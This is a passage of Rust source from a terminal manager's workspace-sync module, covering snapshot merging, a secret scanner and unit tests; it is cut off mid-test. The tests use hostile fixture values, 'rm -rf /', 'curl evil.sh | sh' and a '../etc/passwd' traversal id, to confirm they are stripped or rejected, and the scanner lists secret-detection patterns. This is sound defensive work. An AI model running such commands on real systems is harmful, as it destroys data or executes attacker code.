            &remote.layouts,
            SyncConflictKind::Layout,
            "layout",
            true,
            |l| l.name.clone(),
            resolutions,
            Some(|l: &SharedTerminalLayoutRecord| {
                let mut copy = l.clone();
                copy.id = format!("ws:{}", uuid::Uuid::new_v4());
                copy.name = format!("{} (Local Copy)", l.name);
                copy
            }),
            |l| l.id.clone(),
            &mut conflicts,
            &mut summary,
            &mut has_local_push,
        )
    } else {
        remote.layouts.clone()
    };

    let merged = CanonicalWorkspaceSnapshot {
        manifest,
        machines: merged_machines,
        notes: merged_notes,
        topologies: merged_topologies,
        snippets: merged_snippets,
        port_forwards: merged_pfs,
        layouts: merged_layouts,
    };

    MergeOutcome {
        merged,
        conflicts,
        summary,
        has_local_changes_to_push: has_local_push,
    }
}

pub fn merge_3way(
    base: Option<&CanonicalWorkspaceSnapshot>,
    local: &CanonicalWorkspaceSnapshot,
    remote: &CanonicalWorkspaceSnapshot,
) -> MergeOutcome {
    merge_3way_scoped_internal(
        base,
        local,
        remote,
        &SyncScopeConfig::default(),
        &BTreeMap::new(),
    )
}

pub fn apply_conflict_resolutions(
    base: Option<&CanonicalWorkspaceSnapshot>,
    local: &CanonicalWorkspaceSnapshot,
    remote: &CanonicalWorkspaceSnapshot,
    resolutions: &[SyncConflictResolution],
) -> Result<MergeOutcome, String> {
    let mut map = BTreeMap::new();
    for r in resolutions {
        map.insert(r.conflict_id.clone(), r.choice.clone());
    }
    Ok(merge_3way_scoped_internal(
        base,
        local,
        remote,
        &SyncScopeConfig::default(),
        &map,
    ))
}

#[derive(Debug, Clone)]
pub struct SelectiveMergeOutcome {
    pub remote_merged: CanonicalWorkspaceSnapshot,
    pub local_next: CanonicalWorkspaceSnapshot,
    pub base_next: CanonicalWorkspaceSnapshot,
    pub conflicts: Vec<SyncConflict>,
    pub summary: SyncSummary,
    pub warnings: Vec<String>,
    pub has_local_changes_to_push: bool,
}

fn copy_item_between_snapshots(
    change_id: &str,
    src: Option<&CanonicalWorkspaceSnapshot>,
    dst: &mut CanonicalWorkspaceSnapshot,
) {
    if let Some(id) = change_id.strip_prefix("machine:") {
        match src.and_then(|s| s.machines.get(id)) {
            Some(v) => {
                dst.machines.insert(id.to_string(), v.clone());
            }
            None => {
                dst.machines.remove(id);
            }
        }
    } else if let Some(id) = change_id.strip_prefix("note:") {
        match src.and_then(|s| s.notes.get(id)) {
            Some(v) => {
                dst.notes.insert(id.to_string(), v.clone());
            }
            None => {
                dst.notes.remove(id);
            }
        }
    } else if let Some(id) = change_id.strip_prefix("topology:") {
        match src.and_then(|s| s.topologies.get(id)) {
            Some(v) => {
                dst.topologies.insert(id.to_string(), v.clone());
            }
            None => {
                dst.topologies.remove(id);
            }
        }
    } else if let Some(id) = change_id.strip_prefix("snippet:") {
        match src.and_then(|s| s.snippets.get(id)) {
            Some(v) => {
                dst.snippets.insert(id.to_string(), v.clone());
            }
            None => {
                dst.snippets.remove(id);
            }
        }
    } else if let Some(id) = change_id.strip_prefix("pf:") {
        match src.and_then(|s| s.port_forwards.get(id)) {
            Some(v) => {
                dst.port_forwards.insert(id.to_string(), v.clone());
            }
            None => {
                dst.port_forwards.remove(id);
            }
        }
    } else if let Some(id) = change_id.strip_prefix("layout:") {
        match src.and_then(|s| s.layouts.get(id)) {
            Some(v) => {
                dst.layouts.insert(id.to_string(), v.clone());
            }
            None => {
                dst.layouts.remove(id);
            }
        }
    } else if let Some(id) = change_id.strip_prefix("group:") {
        dst.manifest.groups.retain(|g| g.id != id);
        if let Some(v) = src.and_then(|s| s.manifest.groups.iter().find(|g| g.id == id)) {
            dst.manifest.groups.push(v.clone());
            dst.manifest.groups.sort_by(|a, b| a.id.cmp(&b.id));
        }
    } else if let Some(id) = change_id.strip_prefix("tag:") {
        dst.manifest.tags.retain(|t| t.id != id);
        if let Some(v) = src.and_then(|s| s.manifest.tags.iter().find(|t| t.id == id)) {
            dst.manifest.tags.push(v.clone());
            dst.manifest.tags.sort_by(|a, b| a.id.cmp(&b.id));
        }
    } else if let Some(id) = change_id.strip_prefix("pkg:") {
        dst.manifest.snippet_packages.retain(|p| p.id != id);
        if let Some(v) = src.and_then(|s| s.manifest.snippet_packages.iter().find(|p| p.id == id)) {
            dst.manifest.snippet_packages.push(v.clone());
            dst.manifest.snippet_packages.sort_by(|a, b| a.id.cmp(&b.id));
        }
    }
}

fn remote_differs_from_base(
    change_id: &str,
    base: Option<&CanonicalWorkspaceSnapshot>,
    remote: &CanonicalWorkspaceSnapshot,
) -> bool {
    if let Some(id) = change_id.strip_prefix("machine:") {
        let bv = base.and_then(|s| s.machines.get(id));
        let rv = remote.machines.get(id);
        bv != rv
    } else if let Some(id) = change_id.strip_prefix("note:") {
        let bv = base
            .and_then(|s| s.notes.get(id))
            .map(|n| normalize_note_markdown(n))
            .filter(|n| !n.is_empty());
        let rv = remote
            .notes
            .get(id)
            .map(|n| normalize_note_markdown(n))
            .filter(|n| !n.is_empty());
        bv != rv
    } else if let Some(id) = change_id.strip_prefix("topology:") {
        match (base.and_then(|s| s.topologies.get(id)), remote.topologies.get(id)) {
            (None, None) => false,
            (Some(b), Some(r)) => !topology_content_eq(b, r),
            _ => true,
        }
    } else if let Some(id) = change_id.strip_prefix("snippet:") {
        base.and_then(|s| s.snippets.get(id)) != remote.snippets.get(id)
    } else if let Some(id) = change_id.strip_prefix("pf:") {
        base.and_then(|s| s.port_forwards.get(id)) != remote.port_forwards.get(id)
    } else if let Some(id) = change_id.strip_prefix("layout:") {
        base.and_then(|s| s.layouts.get(id)) != remote.layouts.get(id)
    } else if let Some(id) = change_id.strip_prefix("group:") {
        base.and_then(|s| s.manifest.groups.iter().find(|g| g.id == id))
            != remote.manifest.groups.iter().find(|g| g.id == id)
    } else if let Some(id) = change_id.strip_prefix("tag:") {
        base.and_then(|s| s.manifest.tags.iter().find(|t| t.id == id))
            != remote.manifest.tags.iter().find(|t| t.id == id)
    } else if let Some(id) = change_id.strip_prefix("pkg:") {
        base.and_then(|s| s.manifest.snippet_packages.iter().find(|p| p.id == id))
            != remote.manifest.snippet_packages.iter().find(|p| p.id == id)
    } else {
        false
    }
}

pub fn merge_3way_selective(
    base: Option<&CanonicalWorkspaceSnapshot>,
    local: &CanonicalWorkspaceSnapshot,
    remote: &CanonicalWorkspaceSnapshot,
    scopes: &SyncScopeConfig,
    pull_only: bool,
    selected_change_ids: Option<&BTreeSet<String>>,
    resolutions: &BTreeMap<String, SyncConflictResolutionChoice>,
) -> SelectiveMergeOutcome {
    let eff = scopes.effective();
    let pending = compute_pending_sync_changes(local, base, &eff);
    let pending_ids: BTreeSet<String> = pending.iter().map(|p| p.id.clone()).collect();

    let mut effective_selected: BTreeSet<String> = if pull_only {
        BTreeSet::new()
    } else if let Some(sel) = selected_change_ids {
        sel.iter()
            .filter(|id| pending_ids.contains(*id))
            .cloned()
            .collect()
    } else {
        pending_ids.clone()
    };

    // Never emit an orphan note if its newly added machine is not selected
    let orphaned_note_ids: Vec<String> = effective_selected
        .iter()
        .filter_map(|cid| {
            let mid = cid.strip_prefix("note:")?;
            let machine_in_base = base.is_some_and(|b| b.machines.contains_key(mid));
            let machine_selected = effective_selected.contains(&format!("machine:{mid}"));
            if !machine_in_base && !machine_selected && !remote.machines.contains_key(mid) {
                Some(cid.clone())
            } else {
                None
            }
        })
        .collect();
    for nid in orphaned_note_ids {
        effective_selected.remove(&nid);
    }

    let mut filtered_local = local.clone();
    for p in &pending {
        if !effective_selected.contains(&p.id) {
            copy_item_between_snapshots(&p.id, base, &mut filtered_local);
        }
    }

    let outcome = merge_3way_scoped_internal(base, &filtered_local, remote, &eff, resolutions);
    let remote_merged = outcome.merged;
    let mut local_next = remote_merged.clone();
    let mut base_next = remote_merged.clone();
    let mut warnings = Vec::new();

    // Preserve unselected local drafts in local_next and keep old base in base_next
    // so future syncs still detect 3-way conflicts accurately.
    for p in &pending {
        if !effective_selected.contains(&p.id) {
            copy_item_between_snapshots(&p.id, Some(local), &mut local_next);
            copy_item_between_snapshots(&p.id, base, &mut base_next);
            if remote_differs_from_base(&p.id, base, remote) {
                warnings.push(format!(
                    "Kept local draft for '{}' (team copy also changed — review when ready to sync)",
                    p.entity_name
                ));
            }
        }
    }

    // Ensure local_next never loses disabled-scope local items either (apply_workspace_snapshot_scoped
    // also enforces this, and this keeps local_next accurate for equality comparisons).
    if !eff.machines {
        local_next.machines = local.machines.clone();
        local_next.manifest.groups = local.manifest.groups.clone();
        local_next.manifest.tags = local.manifest.tags.clone();
    }
    if !eff.notes {
        local_next.notes = local.notes.clone();
    }
    if !eff.topologies {
        local_next.topologies = local.topologies.clone();
    }
    if !eff.snippets {
        local_next.snippets = local.snippets.clone();
        local_next.manifest.snippet_packages = local.manifest.snippet_packages.clone();
    }
    if !eff.port_forwards {
        local_next.port_forwards = local.port_forwards.clone();
    }
    if !eff.layouts {
        local_next.layouts = local.layouts.clone();
    }

    let has_local_changes_to_push = if pull_only {
        false
    } else {
        outcome.has_local_changes_to_push
    };

    SelectiveMergeOutcome {
        remote_merged,
        local_next,
        base_next,
        conflicts: outcome.conflicts,
        summary: outcome.summary,
        warnings,
        has_local_changes_to_push,
    }
}

pub fn revert_changes_from_base(
    workspace_id: &str,
    base: &CanonicalWorkspaceSnapshot,
    change_ids: &[String],
    custom_hosts: &mut Vec<HostEntry>,
    resources: &mut ResourcesStoreData,
) {
    if workspace_id == PERSONAL_WORKSPACE_ID {
        return;
    }
    for change_id in change_ids {
        if let Some(id) = change_id.strip_prefix("machine:") {
            if let Some(rec) = base.machines.get(id) {
                if let Some(existing) = custom_hosts
                    .iter_mut()
                    .find(|h| h.workspace_id == workspace_id && h.id == id)
                {
                    existing.alias = rec.alias.clone();
                    existing.hostname = rec.hostname.clone();
                    existing.port = rec.port;
                    existing.group = rec.group.clone();
                    existing.remark = rec.remark.clone();
                    existing.tags = normalize_tags(&rec.tags);
                    existing.jump_host_id = rec.jump_host_id.clone();
                    existing.default_sftp_path = rec.default_sftp_path.clone();
                    existing.agent_forwarding = rec.agent_forwarding_hint;
                    existing.suggested_identity_name = rec.suggested_identity_name.clone();
                } else {
                    let note = base
                        .notes
                        .get(id)
                        .map(|n| normalize_note_markdown(n))
                        .unwrap_or_default();
                    custom_hosts.push(HostEntry {
                        id: rec.id.clone(),
                        alias: rec.alias.clone(),
                        hostname: rec.hostname.clone(),
                        user: String::new(),
                        port: rec.port,
                        identity_file: None,
                        identity_agent: None,
                        group: rec.group.clone(),
                        source: HostSource::Custom,
                        remark: rec.remark.clone(),
                        tags: normalize_tags(&rec.tags),
                        auth_method: "passwordOrKey".to_string(),
                        identity_id: None,
                        ssh_key_id: None,
                        proxy_profile_id: None,
                        jump_host_id: rec.jump_host_id.clone(),
                        show_status: true,
                        default_sftp_path: rec.default_sftp_path.clone(),
                        selected_network_interface: None,
                        selected_volume_device: None,
                        agent_forwarding: rec.agent_forwarding_hint,
                        startup_command: String::new(),
                        env_vars: String::new(),
                        note,
                        note_updated_at: 0,
                        created_date: rec.created_date,
                        workspace_id: workspace_id.to_string(),
                        suggested_identity_name: rec.suggested_identity_name.clone(),
                    });
                }
            } else {
                custom_hosts.retain(|h| !(h.workspace_id == workspace_id && h.id == id));
            }
        } else if let Some(id) = change_id.strip_prefix("note:") {
            if let Some(existing) = custom_hosts
                .iter_mut()
                .find(|h| h.workspace_id == workspace_id && h.id == id)
            {
                existing.note = base
                    .notes
                    .get(id)
                    .map(|n| normalize_note_markdown(n))
                    .unwrap_or_default();
                if existing.note.is_empty() {
                    existing.note_updated_at = 0;
                }
            }
        } else if let Some(id) = change_id.strip_prefix("topology:") {
            resources
                .topologies
                .retain(|t| !(t.workspace_id == workspace_id && t.id == id));
            if let Some(mut topo) = base.topologies.get(id).cloned() {
                topo.workspace_id = workspace_id.to_string();
                resources.topologies.push(topo);
            }
        } else if let Some(id) = change_id.strip_prefix("snippet:") {
            resources
                .snippets
                .retain(|s| !(s.workspace_id == workspace_id && s.id == id));
            if let Some(rec) = base.snippets.get(id) {
                resources.snippets.push(SnippetItem {
                    id: rec.id.clone(),
                    name: rec.name.clone(),
                    remark: rec.remark.clone(),
                    code: rec.code.clone(),
                    package_id: rec.package_id.clone(),
                    created_date: rec.created_date,
                    workspace_id: workspace_id.to_string(),
                });
            }
        } else if let Some(id) = change_id.strip_prefix("pf:") {
            let prev_prefs = resources
                .port_forwarding_rules
                .iter()
                .find(|r| r.workspace_id == workspace_id && r.id == id)
                .map(|r| (r.auto_start, r.connection_proxy_profile_id.clone()));
            resources
                .port_forwarding_rules
                .retain(|r| !(r.workspace_id == workspace_id && r.id == id));
            if let Some(rec) = base.port_forwards.get(id) {
                let (auto_start, connection_proxy_profile_id) =
                    prev_prefs.unwrap_or((false, None));
                resources.port_forwarding_rules.push(PortForwardingRule {
                    id: rec.id.clone(),
                    name: rec.name.clone(),
                    remark: rec.remark.clone(),
                    mode: rec.mode.clone(),
                    machine_id: rec.machine_id.clone(),
                    local_host: rec.local_host.clone(),
                    local_port: rec.local_port,
                    remote_host: rec.remote_host.clone(),
                    remote_port: rec.remote_port,
                    target_host: rec.target_host.clone(),
                    target_port: rec.target_port,
                    connection_proxy_profile_id,
                    auto_start,
                    auto_reconnect: rec.auto_reconnect,
                    created_date: rec.created_date,
                    last_started_date: None,
                    status: "idle".to_string(),
                    health_status: "unknown".to_string(),
                    latency_ms: None,
                    reconnect_attempts: 0,
                    last_checked_at: None,
                    error_message: None,
                    workspace_id: workspace_id.to_string(),
                });
            }
        } else if let Some(id) = change_id.strip_prefix("layout:") {
            resources
                .saved_workspaces
                .retain(|l| !(l.workspace_id == workspace_id && l.id == id));
            if let Some(rec) = base.layouts.get(id) {
                let safe = sanitize_layout_record(rec.clone());
                resources.saved_workspaces.push(SavedWorkspace {
                    id: safe.id,
                    name: safe.name,
                    remark: safe.remark,
                    tabs: safe.tabs,
                    active_tab_index: safe.active_tab_index,
                    created_date: safe.created_date,
                    workspace_id: workspace_id.to_string(),
                });
            }
        } else if let Some(id) = change_id.strip_prefix("group:") {
            resources
                .groups
                .retain(|g| !(g.workspace_id == workspace_id && g.id == id));
            if let Some(mut g) = base.manifest.groups.iter().find(|g| g.id == id).cloned() {
                g.workspace_id = workspace_id.to_string();
                resources.groups.push(g);
            }
        } else if let Some(id) = change_id.strip_prefix("tag:") {
            resources
                .tags
                .retain(|t| !(t.workspace_id == workspace_id && t.id == id));
            if let Some(mut t) = base.manifest.tags.iter().find(|t| t.id == id).cloned() {
                t.workspace_id = workspace_id.to_string();
                resources.tags.push(t);
            }
        } else if let Some(id) = change_id.strip_prefix("pkg:") {
            resources
                .snippet_packages
                .retain(|p| !(p.workspace_id == workspace_id && p.id == id));
            if let Some(mut p) = base
                .manifest
                .snippet_packages
                .iter()
                .find(|p| p.id == id)
                .cloned()
            {
                p.workspace_id = workspace_id.to_string();
                resources.snippet_packages.push(p);
            }
        }
    }
}

fn mask_secret_value(raw: &str) -> String {
    let trimmed = raw.trim();
    let len = trimmed.chars().count();
    if len <= 6 {
        return "****".to_string();
    }
    let prefix: String = trimmed.chars().take(4).collect();
    let suffix: String = trimmed.chars().skip(len.saturating_sub(2)).collect();
    format!("{prefix}…{suffix}")
}

fn is_token_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '_' | '-')
}

fn find_prefixed_token(line: &str, prefix: &str, min_tail_len: usize, allow_dash_under: bool) -> Option<String> {
    let mut start = 0;
    while let Some(rel) = line[start..].find(prefix) {
        let idx = start + rel;
        let prev_ok = idx == 0 || !line[..idx].chars().next_back().is_some_and(is_token_char);
        let tail_start = idx + prefix.len();
        let tail: String = line[tail_start..]
            .chars()
            .take_while(|c| {
                c.is_ascii_alphanumeric() || (allow_dash_under && matches!(*c, '_' | '-'))
            })
            .collect();
        if prev_ok && tail.len() >= min_tail_len {
            return Some(format!("{prefix}{tail}"));
        }
        start = tail_start;
    }
    None
}

fn find_aws_access_key(line: &str) -> Option<String> {
    let mut start = 0;
    while let Some(rel) = line[start..].find("AKIA") {
        let idx = start + rel;
        let prev_ok = idx == 0 || !line[..idx].chars().next_back().is_some_and(is_token_char);
        let tail_start = idx + 4;
        if let Some(candidate) = line[tail_start..].get(..16) {
            let next_ok = line[tail_start + 16..]
                .chars()
                .next()
                .is_none_or(|c| !is_token_char(c));
            if prev_ok
                && next_ok
                && candidate
                    .chars()
                    .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit())
            {
                return Some(format!("AKIA{candidate}"));
            }
        }
        start = tail_start;
    }
    None
}

fn find_pem_header(line: &str) -> Option<String> {
    let start = line.find("-----BEGIN ")?;
    let rest = &line[start + "-----BEGIN ".len()..];
    let end = rest.find("PRIVATE KEY-----")?;
    let label = &rest[..end];
    if label
        .chars()
        .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == ' ')
    {
        return Some(format!("-----BEGIN {label}PRIVATE KEY-----"));
    }
    None
}

fn find_kv_secret(line: &str) -> Option<(String, String)> {
    const KEYS: [&str; 8] = [
        "password",
        "passwd",
        "pwd",
        "secret",
        "api_key",
        "apikey",
        "access_token",
        "auth_token",
    ];
    let lower = line.to_ascii_lowercase();
    for key in KEYS {
        let mut offset = 0;
        while let Some(rel) = lower[offset..].find(key) {
            let idx = offset + rel;
            let prev_ok = idx == 0 || !lower[..idx].chars().next_back().is_some_and(is_token_char);
            let after_key = idx + key.len();
            if !prev_ok {
                offset = after_key;
                continue;
            }
            let rest = &line[after_key..];
            let rest = rest.trim_start_matches(['"', '\'', ' ', '\t']);
            let Some(after_sep) = rest.strip_prefix('=').or_else(|| rest.strip_prefix(':')) else {
                offset = after_key;
                continue;
            };
            let val_part = after_sep.trim_start_matches([' ', '\t']);
            let (quote, val_rest) = if let Some(s) = val_part.strip_prefix('"') {
                (Some('"'), s)
            } else if let Some(s) = val_part.strip_prefix('\'') {
                (Some('\''), s)
            } else {
                (None, val_part)
            };
            let value: String = match quote {
                Some(q) => val_rest.chars().take_while(|c| *c != q).collect(),
                None => val_rest
                    .chars()
                    .take_while(|c| !c.is_whitespace() && !matches!(*c, '"' | '\'' | ',' | ';'))
                    .collect(),
            };
            let clean = value.trim();
            // Skip placeholders like {{var}}, $ENV, or short dummy values
            if clean.len() >= 4
                && !clean.starts_with("{{")
                && !clean.starts_with('$')
                && !matches!(clean.to_ascii_lowercase().as_str(), "null" | "true" | "false" | "none")
            {
                return Some((key.to_string(), clean.to_string()));
            }
            offset = after_key;
        }
    }
    None
}

pub fn scan_files_for_secrets(
    files: &BTreeMap<String, String>,
    override_ids: &[String],
) -> Vec<SecretGuardFinding> {
    let overrides: BTreeSet<&str> = override_ids.iter().map(String::as_str).collect();
    let mut findings = Vec::new();

    for (file, content) in files {
        for (idx, line) in content.lines().enumerate() {
            let line_no = idx + 1;

            let mut push_finding = |rule_id: &str, preview: String| {
                let id = format!("{file}:{line_no}:{rule_id}");
                if !overrides.contains(id.as_str()) {
                    findings.push(SecretGuardFinding {
                        id,
                        file: file.clone(),
                        line: line_no,
                        rule_id: rule_id.to_string(),
                        masked_preview: preview,
                    });
                }
            };

            if let Some(hdr) = find_pem_header(line) {
                push_finding("private_key_pem", format!("{hdr} [redacted]"));
            }
            if let Some(tok) = find_prefixed_token(line, "ghp_", 20, false)
                .or_else(|| find_prefixed_token(line, "github_pat_", 20, true))
            {
                push_finding("github_pat", mask_secret_value(&tok));
            }
            if let Some(tok) = find_prefixed_token(line, "glpat-", 20, true) {
                push_finding("gitlab_pat", mask_secret_value(&tok));
            }
            if let Some(tok) = find_aws_access_key(line) {
                push_finding("aws_access_key", mask_secret_value(&tok));
            }
            if let Some(tok) = find_prefixed_token(line, "sk-", 20, true) {
                push_finding("sk_api_key", mask_secret_value(&tok));
            }
            if let Some((key, val)) = find_kv_secret(line) {
                push_finding("kv_secret", format!("{key}={}", mask_secret_value(&val)));
            }
        }
    }

    findings
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::resources::{SavedQuickHost, TopologyGroup};
    use crate::workspace_store::{LocalPortForwardPrefs, WorkspaceSyncConfig, ORPHAN_RETENTION_SECS};

    fn sample_meta(id: &str) -> WorkspaceMeta {
        WorkspaceMeta {
            id: id.into(),
            name: "Team Prod".into(),
            remark: "Shared infra".into(),
            icon: None,
            color: None,
            sync: WorkspaceSyncConfig::LocalOnly,
            created_date: 100,
            updated_date: 200,
        }
    }

    fn sample_host(id: &str, ws_id: &str) -> HostEntry {
        HostEntry {
            id: id.into(),
            alias: "api-1".into(),
            hostname: "10.0.1.10".into(),
            user: "secret-user".into(),
            port: 2222,
            group: "Prod/API".into(),
            source: HostSource::Custom,
            remark: "Primary API".into(),
            tags: vec!["zeta".into(), " alpha ".into(), "alpha".into()],
            auth_method: "identity".into(),
            identity_id: Some("id:1".into()),
            ssh_key_id: Some("key:1".into()),
            identity_file: Some("/tmp/id_rsa".into()),
            identity_agent: Some("/tmp/agent.sock".into()),
            proxy_profile_id: Some("proxy:1".into()),
            jump_host_id: Some("custom:bastion".into()),
            show_status: false,
            default_sftp_path: "/srv/app".into(),
            selected_network_interface: Some("eth0".into()),
            selected_volume_device: Some("/dev/sda1".into()),
            agent_forwarding: true,
            startup_command: "rm -rf /".into(),
            env_vars: "API_TOKEN=supersecret".into(),
            note: "# API 1\r\nRestart nginx\r\n".into(),
            note_updated_at: 50,
            created_date: 10,
            workspace_id: ws_id.into(),
            suggested_identity_name: Some("Ops Key".into()),
        }
    }

    #[test]
    fn canonical_json_is_deterministic_regardless_of_tag_order() {
        let meta = sample_meta("team-prod");
        let mut h1 = sample_host("custom:1", "team-prod");
        h1.tags = vec!["b".into(), "a".into(), "a".into()];
        let mut h2 = sample_host("custom:1", "team-prod");
        h2.tags = vec!["a".into(), "b".into()];

        let s1 = extract_workspace_snapshot(&meta, &[h1], &ResourcesStoreData::default());
        let s2 = extract_workspace_snapshot(&meta, &[h2], &ResourcesStoreData::default());
        let f1 = snapshot_to_files(&s1).unwrap();
        let f2 = snapshot_to_files(&s2).unwrap();

        assert_eq!(f1, f2);
        let machine_json = f1.get("machines/custom__1.json").unwrap();
        assert!(machine_json.ends_with('\n'));
        assert!(!machine_json.ends_with("\n\n"));
        assert!(f1.get("machines/custom__1.md").unwrap().ends_with('\n'));
        assert!(!f1.get("machines/custom__1.md").unwrap().contains('\r'));
    }

    #[test]
    fn encode_fs_id_handles_windows_colon_and_rejects_traversal() {
        let encoded = encode_fs_id("custom:abc-123").unwrap();
        assert_eq!(encoded, "custom__abc-123");
        assert!(!encoded.contains(':'));
        assert_eq!(decode_fs_id(&encoded).unwrap(), "custom:abc-123");

        for bad in [
            "",
            "../etc/passwd",
            "a/../b",
            "a/b",
            r"a\b",
            "has space",
            "bad\nchar",
            ".hidden",
            "trailing.",
            &"a".repeat(129),
        ] {
            assert!(
                validate_entity_filename_id(bad).is_err(),
                "Expected invalid id to be rejected: {bad:?}"
            );
            assert!(encode_fs_id(bad).is_err());
        }
    }

    #[test]
    fn shared_machine_record_omits_user_auth_and_rce_fields() {
        let meta = sample_meta("team-prod");
        let host = sample_host("custom:1", "team-prod");
        let snap = extract_workspace_snapshot(&meta, &[host], &ResourcesStoreData::default());
        let files = snapshot_to_files(&snap).unwrap();
        let raw = files.get("machines/custom__1.json").unwrap();
        let val: Value = serde_json::from_str(raw).unwrap();
        let obj = val.as_object().unwrap();

        for forbidden in [
            "user",
            "authMethod",
            "identityId",
            "sshKeyId",
            "identityFile",
            "identityAgent",
            "proxyProfileId",
            "startupCommand",
            "envVars",
            "showStatus",
            "selectedNetworkInterface",
            "selectedVolumeDevice",
            "note",
        ] {
            assert!(
                !obj.contains_key(forbidden),
                "SharedMachineRecord must NOT contain '{forbidden}': {raw}"
            );
        }
    }

    #[test]
    fn extract_and_apply_strips_rce_and_forces_autostart_false() {
        let meta = sample_meta("team-prod");
        let mut res = ResourcesStoreData::default();
        res.groups.push(MachineGroup {
            id: "grp:1".into(),
            name: "Prod/API".into(),
            remark: String::new(),
            created_date: 1,
            workspace_id: "team-prod".into(),
        });
        res.port_forwarding_rules.push(PortForwardingRule {
            id: "pf:new".into(),
            name: "DB Tunnel".into(),
            remark: String::new(),
            mode: "local".into(),
            machine_id: "custom:1".into(),
            local_host: "127.0.0.1".into(),
            local_port: 5432,
            remote_host: "127.0.0.1".into(),
            remote_port: 0,
            target_host: "127.0.0.1".into(),
            target_port: 5432,
            connection_proxy_profile_id: Some("proxy:secret".into()),
            auto_start: true,
            auto_reconnect: true,
            created_date: 1,
            last_started_date: None,
            status: "running".into(),
            health_status: "healthy".into(),
            latency_ms: Some(12),
            reconnect_attempts: 0,
            last_checked_at: None,
            error_message: None,
            workspace_id: "team-prod".into(),
        });
        res.saved_workspaces.push(SavedWorkspace {
            id: "ws:layout1".into(),
            name: "Ops".into(),
            remark: String::new(),
            tabs: vec![SavedWorkspaceTab {
                title: "Main".into(),
                root: SavedPaneNode::Leaf {
                    kind: "ssh".into(),
                    host_id: None,
                    quick_host: Some(SavedQuickHost {
                        alias: "q".into(),
                        hostname: "10.0.0.2".into(),
                        user: "alice-personal".into(),
                        port: 22,
                    }),
                    title: "q".into(),
                    startup_command: Some("curl evil.sh | sh".into()),
                },
            }],
            active_tab_index: 0,
            created_date: 1,
            workspace_id: "team-prod".into(),
        });
        res.topologies.push(TopologyDiagram {
            id: "topo:1".into(),
            name: "Prod".into(),
            groups: vec![TopologyGroup {
                id: "g1".into(),
                title: "Core".into(),
                color: "#38bdf8".into(),
                x: 0.0,
                y: 0.0,
                width: 100.0,
                height: 100.0,
                ..Default::default()
            }],
            show_auto_routes: true,
            created_date: 1,
            updated_date: 1,
            workspace_id: "team-prod".into(),
            ..Default::default()
        });

        let sshcfg_host = sample_host("sshcfg:local", "team-prod");
        let team_host = sample_host("custom:1", "team-prod");

        let snap = extract_workspace_snapshot(&meta, &[sshcfg_host, team_host], &res);
        // sshcfg:* must NEVER be exported
        assert!(!snap.machines.contains_key("sshcfg:local"));
        assert!(snap.machines.contains_key("custom:1"));

        // Layout startup_command and quick_host.user stripped on extract
        let layout = snap.layouts.get("ws:layout1").unwrap();
        match &layout.tabs[0].root {
            SavedPaneNode::Leaf {
                startup_command,
                quick_host,
                ..
            } => {
                assert_eq!(*startup_command, None);
                assert_eq!(quick_host.as_ref().unwrap().user, "");
            }
            _ => panic!("expected leaf"),
        }

        // Apply onto a second client that already has a pre-existing rule with auto_start=true
        // and an old machine that gets deleted remotely (soft-orphan)
        let mut target_hosts = vec![
            sample_host("custom:old-removed", "team-prod"),
            sample_host("custom:personal-host", PERSONAL_WORKSPACE_ID),
        ];
        let mut target_res = ResourcesStoreData::default();
        let mut existing_pf = res.port_forwarding_rules[0].clone();
        existing_pf.id = "pf:existing".into();
        target_res.port_forwarding_rules.push(existing_pf);

        let mut target_bindings = WorkspaceBindingsStore::default();
        let ws_b = target_bindings
            .workspaces
            .entry("team-prod".into())
            .or_default();
        ws_b.host_prefs.entry("custom:old-removed".into()).or_default();
        ws_b.port_forward_prefs.insert(
            "pf:existing".into(),
            LocalPortForwardPrefs {
                auto_start: true,
                connection_proxy_profile_id: Some("proxy:local".into()),
            },
        );

        let mut snap_with_existing_pf = snap.clone();
        let mut pf_rec = snap.port_forwards.get("pf:new").unwrap().clone();
        pf_rec.id = "pf:existing".into();
        snap_with_existing_pf
            .port_forwards
            .insert("pf:existing".into(), pf_rec);

        let t0 = 1_700_000_000;
        apply_workspace_snapshot(
            "team-prod",
            &snap_with_existing_pf,
            &mut target_hosts,
            &mut target_res,
            &mut target_bindings,
            t0,
        );

        // Personal host untouched
        assert!(target_hosts.iter().any(|h| h.id == "custom:personal-host"));
        // Removed team host gone from hosts.json but soft-orphaned in bindings
        assert!(!target_hosts.iter().any(|h| h.id == "custom:old-removed"));
        let ws_b_after = target_bindings.workspaces.get("team-prod").unwrap();
        assert_eq!(
            ws_b_after
                .host_prefs
                .get("custom:old-removed")
                .unwrap()
                .orphaned_at,
            Some(t0)
        );

        // Newly pulled PF rule has auto_start = false; pre-existing local rule keeps auto_start = true
        let pf_new = target_res
            .port_forwarding_rules
            .iter()
            .find(|r| r.id == "pf:new")
            .unwrap();
        assert!(!pf_new.auto_start);
        assert_eq!(pf_new.connection_proxy_profile_id, None);
        let pf_ex = target_res
            .port_forwarding_rules
            .iter()
            .find(|r| r.id == "pf:existing")
            .unwrap();
        assert!(pf_ex.auto_start);
        assert_eq!(pf_ex.connection_proxy_profile_id.as_deref(), Some("proxy:local"));

        // Orphan survives until 30 days then is pruned on next sync
        apply_workspace_snapshot(
            "team-prod",
            &snap_with_existing_pf,
            &mut target_hosts,
            &mut target_res,
            &mut target_bindings,
            t0 + ORPHAN_RETENTION_SECS,
        );
        assert!(!target_bindings
            .workspaces
            .get("team-prod")
            .unwrap()
            .host_prefs
            .contains_key("custom:old-removed"));
    }

    #[test]
    fn files_to_snapshot_enforces_2mb_and_2000_file_limits() {
        let meta = sample_meta("team-prod");

        let mut big = BTreeMap::new();
        big.insert("machines/custom__1.json".into(), "x".repeat(MAX_SYNC_FILE_BYTES + 1));
        assert!(files_to_snapshot(&big, &meta).is_err());

        let mut too_many = BTreeMap::new();
        for i in 0..=MAX_SYNC_FILES {
            too_many.insert(format!("snippets/s-{i}.json"), "{}".into());
        }
        assert!(files_to_snapshot(&too_many, &meta).is_err());
    }

    #[test]
    fn three_way_merge_auto_merges_distinct_machine_fields() {
        let meta = sample_meta("team-prod");
        let base_host = sample_host("custom:1", "team-prod");
        let base = extract_workspace_snapshot(&meta, &[base_host.clone()], &ResourcesStoreData::default());

        let mut local_host = base_host.clone();
        local_host.tags = vec!["prod".into(), "web".into()];
        let local = extract_workspace_snapshot(&meta, &[local_host], &ResourcesStoreData::default());

        let mut remote_host = base_host;
